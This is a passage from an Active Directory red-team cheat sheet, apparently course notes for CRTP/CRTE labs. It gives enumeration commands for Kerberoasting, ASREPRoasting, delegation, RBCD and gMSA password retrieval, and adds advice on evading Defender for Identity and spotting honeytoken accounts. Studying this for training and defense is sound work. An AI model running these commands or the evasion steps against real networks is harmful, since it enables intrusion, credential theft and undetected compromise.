- The last command gets the Trusted Domain Objects (TDOs) directly over LDAP.

🕵️ **OPSEC:** 🟢

### 🧠 Trust types (in pictures)

**1) Direction:**

**2) Transitivity:**

**3) Types:**

---

# 3️⃣ Other tools

## Invoke-SessionHunter

[![GitHub](https://img.shields.io/badge/GitHub-Leo4j%2FInvoke--SessionHunter-181717?logo=github)](https://github.com/Leo4j/Invoke-SessionHunter)

```powershell
Invoke-SessionHunter -NoPortScan -RawResults | select Hostname,UserSession,Access
Invoke-SessionHunter -NoPortScan -RawResults -Targets C:\AD\Tools\servers.txt | select Hostname,UserSession,Access
```

📌 **Explanation:** It finds machines with sessions (such as a Domain Admin's) by reading the **Remote Registry** (`HKEY_USERS`), without needing Local Admin. The `Access` column tells you whether you are admin on the machine. `-Targets` takes a machine list from a file instead of the whole domain.
🕵️ **OPSEC:** 🟡 with `-Targets` (few machines, and it avoids MDI's detections on `NetSessionEnum`), 🔴 across the whole domain.

## Find-PSRemotingLocalAdminAccess / Find-WMILocalAdminAccess

[![GitHub](https://img.shields.io/badge/GitHub-samratashok-181717?logo=github)](https://github.com/samratashok)

> ℹ️ Scripts by Nikhil Mittal (author of the CRTP course), shipped with the lab tools in `C:\AD\Tools`. The badge points to his GitHub account, not a specific repo.

```powershell
. C:\AD\Tools\Find-PSRemotingLocalAdminAccess.ps1
Find-PSRemotingLocalAdminAccess

. C:\AD\Tools\Find-WMILocalAdminAccess.ps1
Find-WMILocalAdminAccess -ComputerFile C:\AD\Tools\servers.txt
```

📌 **Explanation:** Alternatives to `Find-LocalAdminAccess`: they try to connect to each machine over **PowerShell Remoting (5985)** or **WMI (135 + dynamic RPC)**. If the connection succeeds, you are Local Admin. Useful when SMB is blocked.
🕵️ **OPSEC:** 🔴 Logon attempts on many machines (Event 4624 / 4625 on each one). Use a specific machine list if you can.

## SharpView

[![GitHub](https://img.shields.io/badge/GitHub-tevora--threat%2FSharpView-181717?logo=github)](https://github.com/tevora-threat/SharpView)

```powershell
.\SharpView.exe Get-DomainUser -Identity <user>
.\SharpView.exe Get-DomainGroupMember -Identity "Domain Admins"
.\SharpView.exe Find-LocalAdminAccess
```

📌 **Explanation:** A C# version of PowerView with the same command names and parameters. Useful when PowerShell is blocked or monitored (Constrained Language Mode / Script Block Logging), or with `execute-assembly` in a C2.
🕵️ **OPSEC:** 🟡 Not recorded in Script Block Logging, but Defender knows the binary if it is written to disk. The queries themselves have the same OPSEC as the matching PowerView command.

## SharpHound + BloodHound

[![GitHub](https://img.shields.io/badge/GitHub-SpecterOps%2FSharpHound-181717?logo=github)](https://github.com/SpecterOps/SharpHound)
[![GitHub](https://img.shields.io/badge/GitHub-SpecterOps%2FBloodHound-181717?logo=github)](https://github.com/SpecterOps/BloodHound)

```powershell
.\SharpHound.exe -c All                 # everything
.\SharpHound.exe -c DCOnly              # LDAP only, from the DC (quieter)
.\SharpHound.exe -c All --stealth       # reduces the number of machines it touches
.\SharpHound.exe -c Session --loop      # collects sessions at intervals

# the PowerShell version
. .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All
```

📌 **Explanation:** **SharpHound** is the collector: it gathers users, groups, ACLs, sessions and trusts into a zip file. **BloodHound** draws them as a graph and automatically computes the **shortest path to Domain Admin**. It covers nearly everything in this cheat sheet in one go.
🕵️ **OPSEC:** 🔴 with `-c All` (huge LDAP + SMB to every machine; MDI and EDRs know it). 🟡 with `-c DCOnly`.

## SharpADWS

[![GitHub](https://img.shields.io/badge/GitHub-wh0amitz%2FSharpADWS-181717?logo=github)](https://github.com/wh0amitz/SharpADWS)

```powershell
SharpADWS.exe Cache                                   # cache: every account's name → its SID
SharpADWS.exe Acl -user                               # ACLs for all users (-groups / -computers / -gpos)
SharpADWS.exe Acl -dn "CN=Users,DC=us,DC=techcorp,DC=local" -scope Subtree -rid 1000   # ACLs for users with RID > 1000
SharpADWS.exe DCSync -action list                     # who has DCSync
```

📌 **Explanation:** A C# tool that talks to **ADWS (9389)** exactly like the AD Module (not LDAP 389). It returns ACLs, ADCS and delegations, with a **Severity** column that marks dangerous rights. It builds a SID **cache** first to reduce the number of queries.
🕵️ **OPSEC:** 🟢 ADWS traffic resembles normal administration tools, and network-based detection (such as MDI) is not as easy as with LDAP.

## ADSearch

[![GitHub](https://img.shields.io/badge/GitHub-tomcarver16%2FADSearch-181717?logo=github)](https://github.com/tomcarver16/ADSearch)

```powershell
.\ADSearch.exe --search "(objectCategory=user)" --attributes samaccountname,description
.\ADSearch.exe --search "(&(objectCategory=group)(cn=*Admins*))"
.\ADSearch.exe --domain-admins
```

📌 **Explanation:** A C# tool that runs LDAP queries with any filter you write and returns only the attributes you choose. Lighter than PowerView, and you control the size of the query.
🕵️ **OPSEC:** 🟢 / 🟡 depending on the filter. Specific queries are far quieter than pulling everything.

## StandIn

[![GitHub](https://img.shields.io/badge/GitHub-FuzzySecurity%2FStandIn-181717?logo=github)](https://github.com/FuzzySecurity/StandIn)

```powershell
.\StandIn.exe --object samaccountname=<user>     # an object's properties
.\StandIn.exe --group "Domain Admins"            # Members of a group
.\StandIn.exe --delegation                       # accounts with Delegation
.\StandIn.exe --asrep                            # accounts without Kerberos Pre-Auth
.\StandIn.exe --spn                              # accounts with an SPN (Kerberoastable)
```

📌 **Explanation:** A small C# tool for AD post-exploitation: enumeration of users, groups, delegation and ASREPRoastable / Kerberoastable accounts, plus ACL changes.
🕵️ **OPSEC:** 🟢 / 🟡 Specific LDAP queries. `--spn` and `--asrep` are 🟡 (MDI watches SPN enumeration).

---

# 4️⃣ The quietest way (Most OPSEC Playbook)

![How loud each protocol is in enumeration](../images/diag-enum-opsec-ladder.png)
*🟢 **ADWS** (9389): AD Module, SOAPHound and SharpADWS → 🟡 **LDAP**: PowerView, ADSearch, StandIn and `[adsisearcher]` (large filters are monitored) → 🔴 **SMB/RPC to every machine**: Find-LocalAdminAccess, sessions and `SharpHound -c All`.*

> 🧪 **Worked example: an environment with MDI**
> Instead of `SharpHound -c All` (which goes over every machine): (1) users/groups/computers/ACLs with the **AD Module** over ADWS with specific `-Properties` → (2) BloodHound data with **SOAPHound** (ADWS) → (3) sessions with `Invoke-SessionHunter -Targets servers.txt` on **the important servers only** → (4) no `Find-LocalAdminAccess` across the whole domain; try only the machines BloodHound pointed to.

## 🏆 Which tool is quieter?

| Tool | Protocol | On disk? | Script Block Logging | Detection |
|---|---|---|---|---|
| PowerView | LDAP 389 | ✅ / in memory | ✅ logged + AMSI knows it | 🔴 |
| SharpView / SharpHound | LDAP + SMB | ✅ | ❌ | 🔴 known signatures |
| `net.exe` | SAMR (RPC) | — | ❌ | 🟡 MDI detects SAMR recon |
| **AD Module** | **ADWS 9389** | Signed DLL | ✅ but the commands look like normal administration | 🟢 |
| **SOAPHound** | **ADWS 9389** | ✅ | ❌ | 🟢 / 🟡 |
| `[adsisearcher]` (.NET built-in) | LDAP 389 | ❌ no tool at all | ✅ | 🟢 / 🟡 |

**In short:**
- 🥇 **AD Module** for interactive work: signed by Microsoft, and its traffic goes over **ADWS**, the same thing a domain admin uses in `dsa.msc` and PowerShell. ADWS is encrypted and turned into LDAP inside the DC itself, so tools like MDI that analyze LDAP traffic on the network see less.
- 🥈 **SOAPHound** instead of SharpHound when you need BloodHound data: it collects everything over ADWS without touching a single machine.
- 🥉 **`[adsisearcher]`** if you cannot load anything: it is part of .NET itself, with no file and no import.

## 📏 General OPSEC rules (apply them to every command)

1. **Limit the attributes:** do not use `-Properties *`; ask only for what you need (`-Properties description,adminCount`).
2. **Limit the filter:** a specific `-LDAPFilter` is better than `-Filter *` followed by filtering in PowerShell.
3. **The same DC:** use a fixed `-Server <DC>` so the traffic is not spread out oddly.
4. **Stay away from Honeytokens:** before touching a user, check `logonCount`, `lastLogonTimestamp` and `pwdLastSet`: an "admin" account that has never logged in = a trap.
5. **Stay away from `net user /domain` and `net group /domain`:** they use **SAMR**, which MDI detects.
6. **Do not touch the machines:** anything you can learn from LDAP or SYSVOL, learn it there. Scanning machines (SMB / RPC / WMI) is the last resort, and only on specific machines.
7. **Spread it over time:** do not do all the enumeration in one minute. A query now and then looks more natural than 500 in a row.
8. **Save and work offline:** pull the data once, save it (`Export-Clixml`), and work on it without going back to the DC.

---

## 🥇 AD Module – everything in the quietest way

### Setup

```powershell
Import-Module C:\AD\Tools\ADModule-master\Microsoft.ActiveDirectory.Management.dll
Import-Module C:\AD\Tools\ADModule-master\ActiveDirectory\ActiveDirectory.psd1
$DC  = (Get-ADDomainController -Discover).HostName[0]   # one fixed DC
$DN  = (Get-ADDomain -Server $DC).DistinguishedName
New-Item -ItemType Directory -Force .\loot | Out-Null
```

📌 **Explanation:** It imports the module, picks one DC to use in every command, saves the domain's DN and creates a folder for the results.

### Domain + Policy + DCs

```powershell
Get-ADDomain -Server $DC | select DNSRoot,DomainSID,PDCEmulator,ParentDomain,ChildDomains
Get-ADDefaultDomainPasswordPolicy -Server $DC | select MinPasswordLength,LockoutThreshold,LockoutObservationWindow
Get-ADDomainController -Filter * -Server $DC | select HostName,IPv4Address,OperatingSystem
```

📌 **Explanation:** All the domain information, the SID, the password policy and the DCs in 3 small queries.

### Users (once, with only the important attributes)

```powershell
$users = Get-ADUser -Filter * -Server $DC -Properties description,adminCount,memberOf,servicePrincipalName,userAccountControl,sidHistory,logonCount,lastLogonTimestamp,pwdLastSet
$users | Export-Clixml .\loot\users.xml
```

📌 **Explanation:** **One** query gets everything you need about users, and all filtering afterwards happens offline on `$users` without talking to the DC again:

```powershell
$users | ?{$_.adminCount -eq 1} | select samaccountname                                  # privileged users
$users | ?{$_.description} | select samaccountname,description                           # the Description
$users | ?{$_.sidHistory} | select samaccountname,sidHistory                             # SID History
$users | ?{$_.servicePrincipalName} | select samaccountname,servicePrincipalName         # Kerberoastable
$users | ?{$_.userAccountControl -band 4194304} | select samaccountname                  # without Pre-Auth (ASREPRoast)
$users | ?{$_.userAccountControl -band 524288} | select samaccountname                   # Unconstrained Delegation
$users | ?{$_.adminCount -eq 1 -and $_.logonCount -eq 0} | select samaccountname         # ⚠️ probably a Honeytoken
```

🕵️ **OPSEC:** 🟢 / 🟡 One query instead of dozens. If the domain is very large, split it by OU with `-SearchBase`.

### Computers

```powershell
$computers = Get-ADComputer -Filter * -Server $DC -Properties dNSHostName,operatingSystem,userAccountControl,msDS-AllowedToDelegateTo,msDS-AllowedToActOnBehalfOfOtherIdentity,ms-Mcs-AdmPwd,lastLogonTimestamp
$computers | Export-Clixml .\loot\computers.xml

$computers | select dNSHostName,operatingSystem
$computers | ?{$_.userAccountControl -band 524288} | select dNSHostName       # Unconstrained Delegation (excluding DCs)
$computers | ?{$_.'msDS-AllowedToDelegateTo'} | select dNSHostName,msDS-AllowedToDelegateTo   # Constrained Delegation
$computers | ?{$_.'ms-Mcs-AdmPwd'} | select dNSHostName,ms-Mcs-AdmPwd         # the LAPS passwords you can read
```

📌 **Explanation:** All machines + delegation + LAPS in one query, with offline filtering. ⚠️ If you do not want to touch `ms-Mcs-AdmPwd` (it may be audited), remove it from Properties.
🕵️ **OPSEC:** 🟢 (without `-Ping`: you never touch the machines)

### Groups + Members

```powershell
$groups = Get-ADGroup -Filter * -Server $DC -Properties member,adminCount
$groups | Export-Clixml .\loot\groups.xml

Get-ADGroupMember -Identity 'Domain Admins' -Recursive -Server $DC | select samaccountname
Get-ADPrincipalGroupMembership -Identity $env:USERNAME -Server $DC | select name
```

📌 **Explanation:** All groups with their members (the `member` attribute) at once. Afterwards you can look up any group's members offline from `$groups`.
🕵️ **OPSEC:** 🟢 Reading the `member` attribute over LDAP/ADWS is far quieter than `net group /domain` (SAMR).

### OUs + GPOs + Restricted Groups (without touching machines)

```powershell
Get-ADOrganizationalUnit -Filter * -Server $DC -Properties gPLink | select Name,DistinguishedName,gPLink | Export-Clixml .\loot\ous.xml
$gpos = Get-ADObject -SearchBase "CN=Policies,CN=System,$DN" -Filter 'objectClass -eq "groupPolicyContainer"' -Server $DC -Properties displayName,gPCFileSysPath
$gpos | select displayName,Name,gPCFileSysPath

# Local Admins through GPO = Restricted Groups and Group Policy Preferences
$gpos | %{
  $p = $_.gPCFileSysPath
  Get-Content "$p\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf" -ErrorAction SilentlyContinue | Select-String 'Group Membership' -Context 0,10
  Get-Content "$p\Machine\Preferences\Groups\Groups.xml" -ErrorAction SilentlyContinue
}
```

📌 **Explanation:** Instead of `Find-LocalAdminAccess`, which goes over every machine, you read the GPO files from **SYSVOL** on the DC, learn who gets added to Administrators on which OU, and match that to the machines inside the OU. That way you find the Local Admins **without touching a single machine**.
🕵️ **OPSEC:** 🟢 Reading SYSVOL is perfectly normal traffic (every domain machine does it).

### ACLs – on the important objects only

```powershell
$targets = @(
  $DN,                                                     # the domain itself (DCSync)
  "CN=AdminSDHolder,CN=System,$DN",                        # copied onto every privileged account
  (Get-ADGroup 'Domain Admins' -Server $DC).DistinguishedName
) + ($gpos.DistinguishedName)                              # the GPOs

$targets | %{
  $dn = $_
  (Get-Acl "AD:\$dn").Access |
    ?{ $_.ActiveDirectoryRights -match 'GenericAll|GenericWrite|WriteDacl|WriteOwner|ExtendedRight|WriteProperty' -and
       $_.IdentityReference -notmatch 'Domain Admins|Enterprise Admins|SYSTEM|Administrators|Domain Controllers' } |
    select @{n='Object';e={$dn}},IdentityReference,ActiveDirectoryRights,ObjectType
} | Export-Clixml .\loot\acls.xml
```

📌 **Explanation:** Instead of reading the ACL of **every** object in the domain (`Invoke-ACLScanner`), you read only the ACLs that lead to Domain Admin: the domain (DCSync), `AdminSDHolder` (applied to every protected account), the Domain Admins group, and the GPOs. The filter removes the admins' normal rights so only the interesting ones remain.
🕵️ **OPSEC:** 🟢 Dozens of objects instead of tens of thousands.

```powershell
# DCSync – the GUIDs of the two rights
(Get-Acl "AD:\$DN").Access | ?{ $_.ObjectType -in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' } | select IdentityReference,ObjectType
```

📌 **Explanation:** Who can perform DCSync.

### Trusts + Forest

```powershell
Get-ADForest -Server $DC | select Name,RootDomain,Domains,GlobalCatalogs
Get-ADTrust -Filter * -Server $DC | select Source,Target,Direction,IntraForest,ForestTransitive,SIDFilteringForestAware,FilteringQuarantined,TGTDelegation
```

📌 **Explanation:** The forest and all its trusts in two queries.
🕵️ **OPSEC:** 🟢

### Sessions and Local Admin (the only thing that requires touching machines)

```powershell
# 1) identify the candidates offline first (Restricted Groups above + Unconstrained Delegation machines + important servers)
# 2) write them to a small file
# 3) query only those
Invoke-SessionHunter -NoPortScan -RawResults -Targets C:\AD\Tools\servers.txt | select Hostname,UserSession,Access
```

📌 **Explanation:** The AD Module does not know about sessions: that information lives on the machines themselves, not in AD. So you pick candidate machines from the data you collected and query only 3-5 machines instead of the whole domain.
🕵️ **OPSEC:** 🟡 A few specific machines.

---

## 🥈 SOAPHound – BloodHound data over ADWS

[![GitHub](https://img.shields.io/badge/GitHub-FalconForceTeam%2FSOAPHound-181717?logo=github)](https://github.com/FalconForceTeam/SOAPHound)

```powershell
# 1) a cache of SIDs and GUIDs
.\SOAPHound.exe --buildcache -c C:\Users\Public\cache.txt

# 2) collect BloodHound data (users, groups, computers, ACLs, GPOs, OUs, trusts)
.\SOAPHound.exe -c C:\Users\Public\cache.txt --bhdump -o C:\Users\Public\out

# 3) if the domain is large – split the queries
.\SOAPHound.exe -c C:\Users\Public\cache.txt --bhdump -o C:\Users\Public\out --autosplit --threshold 1000
```

📌 **Explanation:** It collects the same LDAP data as SharpHound (everything PowerView and the AD Module return + all ACLs) but over **ADWS** instead of LDAP, and **without touching any machine** (no sessions or local admin scan). Then you upload the JSON to BloodHound and work offline. `--autosplit` splits the query into small parts so it does not look like one huge query.
🕵️ **OPSEC:** 🟢 / 🟡 No LDAP and no SMB. But the binary is on disk, so Defender may catch it by signature.

---

## 🥉 `[adsisearcher]` – without any tool

> 💡 Part of .NET itself: no file to download and no module to import. Use it when you cannot load anything.

### A general template

```powershell
function Search-LDAP ($Filter, [string[]]$Props) {
  $s = [adsisearcher]$Filter
  $s.PageSize = 500
  if ($Props) { $s.PropertiesToLoad.AddRange($Props) }
  $s.FindAll() | %{ $o=@{}; foreach($p in $_.Properties.PropertyNames){ $o[$p]=$_.Properties[$p] -join ';' }; [pscustomobject]$o }
}
```

📌 **Explanation:** A small function that runs any LDAP query and returns only the attributes you asked for. `PageSize` splits the result into pages instead of one huge query.

### Everything you can get with it

```powershell
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()                         # the domain + the DCs
[System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest()                         # the forest + the domains + the GCs
([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()   # the trusts

Search-LDAP '(&(objectCategory=user)(adminCount=1))' samaccountname                            # privileged users
Search-LDAP '(&(objectCategory=user)(description=*))' samaccountname,description               # the Description
Search-LDAP '(&(objectCategory=user)(servicePrincipalName=*))' samaccountname,serviceprincipalname   # Kerberoastable
Search-LDAP '(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' samaccountname   # ASREPRoast
Search-LDAP '(sidHistory=*)' samaccountname,sidhistory                                         # SID History
Search-LDAP '(objectCategory=computer)' dnshostname,operatingsystem                            # the computers
Search-LDAP '(userAccountControl:1.2.840.113556.1.4.803:=524288)' samaccountname               # Unconstrained Delegation
Search-LDAP '(msDS-AllowedToDelegateTo=*)' samaccountname,msds-allowedtodelegateto             # Constrained Delegation
Search-LDAP '(&(objectCategory=group)(cn=Domain Admins))' member                               # Domain Admins members
Search-LDAP '(objectCategory=organizationalUnit)' name,gplink                                  # OUs
Search-LDAP '(objectClass=groupPolicyContainer)' displayname,name,gpcfilesyspath               # the GPOs
Search-LDAP '(objectClass=trustedDomain)' name,trustdirection,trustattributes                  # the TDOs
```

📌 **Explanation:** The same information as the sections above, all through specific LDAP filters. The number `1.2.840.113556.1.4.803` means "bitwise AND" on `userAccountControl` (to filter on a specific flag).

### ACLs with ADSI

```powershell
$domainDN = ([adsi]'LDAP://RootDSE').defaultNamingContext
([adsi]"LDAP://$domainDN").ObjectSecurity.Access | ?{ $_.ObjectType -in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' } | select IdentityReference,ObjectType   # DCSync
([adsi]"LDAP://CN=AdminSDHolder,CN=System,$domainDN").ObjectSecurity.Access | select IdentityReference,ActiveDirectoryRights   # AdminSDHolder
```

📌 **Explanation:** Reading an object's ACL directly with `DirectoryEntry`: the same idea as `Get-Acl "AD:\..."`.
🕵️ **OPSEC:** 🟢 / 🟡 Ordinary LDAP and no tool, but it is still PowerShell, so Script Block Logging records it.

---

# 5️⃣ Enumeration map for each attack (Attack-Specific Enumeration)

📌 **The idea:** The previous sections covered general domain enumeration (users, groups, ACLs, ...). This one is different: for each **known attack** in CRTP/CRTE, it gives the exact sign (attribute/right) that shows it is possible, and the command that finds the target quickly. Anything explained in detail above (ACLs, DCSync, LAPS, GPO, Trusts, Hunting) is only pointed to here, not repeated.

## 🗺️ The complete table

| Attack | The sign you look for | OPSEC | Where the details are |
|---|---|---|---|
| **Kerberoasting** | `servicePrincipalName` present on a user | 🟡 | Below ⬇️ |
| **ASREPRoasting** | The `DONT_REQ_PREAUTH` bit (4194304) in `userAccountControl` | 🟢/🟡 | Below ⬇️ |
| **Unconstrained Delegation** | The `TRUSTED_FOR_DELEGATION` bit (524288) in `userAccountControl` | 🟢 | Below ⬇️ |
| **Constrained Delegation** | `msDS-AllowedToDelegateTo` not empty | 🟢 | Below ⬇️ |
| **RBCD** | `GenericWrite/GenericAll` on a computer + `MachineAccountQuota` | 🟢 | Below ⬇️ |
| **ACL Abuse** (GenericAll/WriteDacl/…) | A dangerous ACL on a user/group/computer | 🟢/🟡 | ⬆️ The 🔐 ACLs section above |
| **DCSync** | `DS-Replication-Get-Changes[-All]` on the domain root | 🟢 | ⬆️ The DCSync section above |
| **LAPS Read** | `ExtendedRight` on `ms-Mcs-AdmPwd` | 🟢 | ⬆️ The LAPS section above |
| **GPO Abuse / Restricted Groups** | The right to modify a GPO linked to an important target | 🟢 | ⬆️ The GPO section above |
| **Shadow Credentials** | The same GenericWrite/GenericAll (above) + `msDS-KeyCredentialLink` | 🟡 | Below ⬇️ |
| **gMSA Password Read** | `PrincipalsAllowedToRetrieveManagedPassword` (`msDS-GroupMSAMembership`) | 🟢 | Below ⬇️ |
| **dMSA / BadSuccessor** | `CreateChild` for `msDS-DelegatedManagedServiceAccount` on any OU | 🟡 | Below ⬇️ |
| **GPP Passwords** (cpassword) | Old XML files in SYSVOL | 🟢 | Below ⬇️ |
| **AdminSDHolder Backdoor** | An unusual ACL on `CN=AdminSDHolder,CN=System` | 🟢 | Below ⬇️ |
| **ADCS Misconfig** (ESC1…) | A template with `ENROLLEE_SUPPLIES_SUBJECT` + Enroll for ordinary users | 🟡 | Below ⬇️ |
| **Password Spraying** | The lockout policy + a user list | 🟡/🔴 | ⬆️ The Domain Policy section above |
| **Local Admin / Lateral Hunting** | Sessions + `Find-*LocalAdminAccess` | 🟡 | ⬆️ The 🎯 Hunting section above |
| **Child → Parent (SID History)** | A Parent-Child trust + SID Filtering off (IntraForest) + DA in the child | 🔴 | Below ⬇️ |
| **Forging an Inter-Realm Ticket (Trust Key)** | The trust account's key (DCSync on it) | 🔴 | Below ⬇️ |
| **SID Filtering Bypass** (External/Forest Trust) | `SIDFilteringForestAware` / `FilteringQuarantined` is off | 🟡 | ⬆️ The Trusts section above + the Trusts note §3.2 |
| **RBCD across a trust** | GenericWrite in the other forest (by SID, not name) | 🟢 | ⬆️ The RBCD section above + the Trusts note §4️⃣ |
| **FSPs / Foreign Group Membership** | `CN=ForeignSecurityPrincipals` contains SIDs from another forest inside a privileged group | 🟢 | Below ⬇️ |
| **PAM Trust / Shadow Principals** | `trustAttributes` contains `PIM_TRUST` + Shadow Principal members | 🟢 | Below ⬇️ |
| **Reversing the trust direction** (with the trust account) | The trust account itself has a password and can get a TGT like any user | 🟡 | ⬆️ The Trusts note §7️⃣ |
| **Trust Transitivity Chaining** | A map of **all** the trusts (not just the direct ones) | 🟢 | Below ⬇️ |
| **DCShadow** | The same rights as DCSync + rights on the Configuration partition | 🔴 | Below ⬇️ |
| **Zerologon** (CVE-2020-1472) | Patch level only (not LDAP) | 🔴 Very | Below ⬇️ |

---

### Find Kerberoasting accounts
```powershell
# PowerView
Get-DomainUser -SPN | select samaccountname,serviceprincipalname,pwdlastset,admincount

# AD Module
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName,PasswordLastSet,admincount |
  select samaccountname,ServicePrincipalName,PasswordLastSet,admincount

# a raw LDAP filter (any tool that understands LDAP)
(&(objectCategory=user)(servicePrincipalName=*))

# Rubeus: statistics + tickets for privileged accounts only
.\Rubeus.exe kerberoast /stats
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap

# from Linux
GetUserSPNs.py domain.local/user:'<password>' -dc-ip <DC-IP> -request
```
📌 **Explanation:** Sort the results by `admincount=1` (privileged users) and an old `pwdlastset` (an old password = more likely to be weak), and skip **krbtgt** and any computer account (their SPNs are usually useless: a long random hash that is hard to crack).
🕵️ **OPSEC:** 🟡 Requesting a TGS for many SPNs at once causes a spike in Event **4769** (especially with RC4 encryption). Use `/ldapfilter` to target only what you need rather than hitting every SPN at once.
📎 **Exploitation (cracking the hash):** the [AD-Privilege-Escalation](AD-Privilege-Escalation.md) note.

---

### Find ASREPRoasting accounts
```powershell
# PowerView
Get-DomainUser -PreauthNotRequired | select samaccountname

# AD Module
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth | select samaccountname

# a raw LDAP filter
(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))

# Rubeus
.\Rubeus.exe asreproast /nowrap

# from Linux: without any credentials if all you have is a username list
GetNPUsers.py domain.local/ -usersfile users.txt -no-pass -dc-ip <DC-IP>
```
📌 **Explanation:** The user must have the **"Do not require Kerberos preauthentication"** flag. The advantage of this attack is that you can try it **with no credentials at all** if you just have a username list (`-usersfile` + `-no-pass`).
🕵️ **OPSEC:** 🟢/🟡 Slightly quieter than Kerberoasting, but it still creates Event **4768** (AS-REQ) and may be noticed if run on a large batch of users at once.
📎 **Exploitation:** the [AD-Privilege-Escalation](AD-Privilege-Escalation.md) note.

---

### Find Unconstrained Delegation machines
```powershell
# PowerView
Get-DomainComputer -Unconstrained | select dnshostname

# AD Module
Get-ADComputer -Filter {TrustedForDelegation -eq $true} -Properties TrustedForDelegation | select dnshostname

# a raw LDAP filter
(userAccountControl:1.2.840.113556.1.4.803:=524288)
```
📌 **Explanation:** Any computer with this flag (**except the DCs themselves**, which are always Unconstrained by default, and that is normal) is an excellent target: if a Domain Admin logs on to it, or you force them to authenticate to you (**PrinterBug / PetitPotam** coercion), you will find a full TGT stored in its memory.
🕵️ **OPSEC:** 🟢 The query itself is very quiet, but the coercion that follows is 🔴 and noticeable.
📎 **Exploitation:** the [AD-Kerberos-Delegation](AD-Kerberos-Delegation.md) note.

---

### Find Constrained Delegation
```powershell
# PowerView
Get-DomainUser -TrustedToAuth
Get-DomainComputer -TrustedToAuth
# or in general (regardless of user/computer)
Get-DomainObject -LDAPFilter '(msDS-AllowedToDelegateTo=*)' | select samaccountname,msDS-AllowedToDelegateTo,useraccountcontrol

# AD Module
Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo,useraccountcontrol
```
📌 **Explanation:** If the attribute is filled, check the **`TRUSTED_TO_AUTH_FOR_DELEGATION`** bit (`0x1000000`/16777216) in `userAccountControl`: present → **Protocol Transition** is enabled (you can do S4U2Self without needing a real ticket from the target user). Absent → you need the original user's ticket first, before S4U2Proxy.
🕵️ **OPSEC:** 🟢 The enumeration is quiet.
📎 **Exploitation:** the [AD-Kerberos-Delegation](AD-Kerberos-Delegation.md) note.

---

### Preparing an RBCD attack
```powershell
# do I or my group have GenericWrite or GenericAll on any computer?
Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match 'GenericWrite|GenericAll|WriteProperty' }

# if you will create a fake machine account: check that MachineAccountQuota is not zero
# PowerView
Get-DomainObject -Identity (Get-NetDomain) -Properties ms-DS-MachineAccountQuota
# AD Module
Get-ADObject (Get-ADDomain).DistinguishedName -Properties ms-DS-MachineAccountQuota
```
📌 **Explanation:** You will rarely find RBCD **ready-made** (`msDS-AllowedToActOnBehalfOfOtherIdentity` already filled). You are looking for **the ability to set it up yourself**: GenericWrite/GenericAll on a target machine + an account you control (an existing one, or a new computer account you create yourself if `MachineAccountQuota > 0`; the default is 10).
🕵️ **OPSEC:** 🟢 The check is quiet; writing the attribute itself is 🟡 (Event **4742**).
📎 **Exploitation:** the [AD-Kerberos-Delegation](AD-Kerberos-Delegation.md) and [AD-Lateral-Movement](AD-Lateral-Movement.md) notes (RBCD across a trust).

---

### Find Shadow Credentials opportunities
```powershell
# above, in the ACLs section: any GenericWrite/GenericAll on a user or computer is enough
# has someone already planted a key?
Get-DomainUser -Properties msDS-KeyCredentialLink | ? { $_.'msDS-KeyCredentialLink' } | select samaccountname

# Whisker: list/add keys
.\Whisker.exe list /target:<user_or_computer>
```
📌 **Explanation:** Any GenericWrite/GenericAll on a user or machine = you can plant a "key" on it (`msDS-KeyCredentialLink`) and get a TGT with PKINIT **without knowing or changing the password** (much quieter than Reset Password). The domain must be at **Functional Level 2016+** or have a working **Enterprise CA** (PKINIT needs a certificate).
🕵️ **OPSEC:** 🟡 Writing the attribute creates Event **5136**, and MDI monitors unusual PKINIT requests.
📎 **Details:** [AD-Domain-Persistence](AD-Domain-Persistence.md) and [AD-Privilege-Escalation](AD-Privilege-Escalation.md).

---

### Find gMSAs and who can read their password
```powershell
# PowerView: every gMSA in the domain
Get-DomainObject -LDAPFilter '(objectClass=msDS-GroupManagedServiceAccount)' -Properties samaccountname,distinguishedname,msds-groupmsamembership

# AD Module: who is allowed to retrieve the password (PrincipalsAllowedToRetrieveManagedPassword)
Get-ADServiceAccount -Filter * -Properties PrincipalsAllowedToRetrieveManagedPassword |
  select Name,PrincipalsAllowedToRetrieveManagedPassword

# actually retrieving the password (if you or your machine are among those allowed)
# from Linux
GMSADumper.py -u user -p '<password>' -d domain.local -l <DC-IP>

# PowerShell — DSInternals
Get-ADServiceAccount gmsa01 -Properties 'msDS-ManagedPassword' |
  Get-ADMSAPassword | ConvertTo-NTHash
```
📌 **Explanation:** A gMSA is a service account whose password **changes automatically every 30 days**, and "who can read it" is stored in `PrincipalsAllowedToRetrieveManagedPassword`, usually a group or a specific computer account (for example the servers running the service). If you get **any of the allowed accounts** (a user in the group, or Local System on any machine in the list), you can retrieve the gMSA password yourself and use it without needing NTDS.dit.
🕵️ **OPSEC:** 🟢 Reading the attribute is ordinary LDAP. Retrieving the password as an allowed principal is quiet too (a normal operation for authorized accounts), but doing it from an unusual place/user may draw the attention of behavior analytics.
📎 There is no separate exploitation note. Once you have the password, use it like any NTLM hash (Pass-the-Hash, or Kerberos directly).

---

### Inheriting another account's full privileges (dMSA / BadSuccessor)
```powershell
# do I have CreateChild for a dMSA on any OU in the domain? (this is the important question)
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs |
  ? { $_.ObjectAceType -eq 'msDS-DelegatedManagedServiceAccount' -and $_.ActiveDirectoryRights -match 'CreateChild' } |
  select ObjectDN,@{N='Identity';E={ConvertFrom-SID $_.SecurityIdentifier}},ActiveDirectoryRights

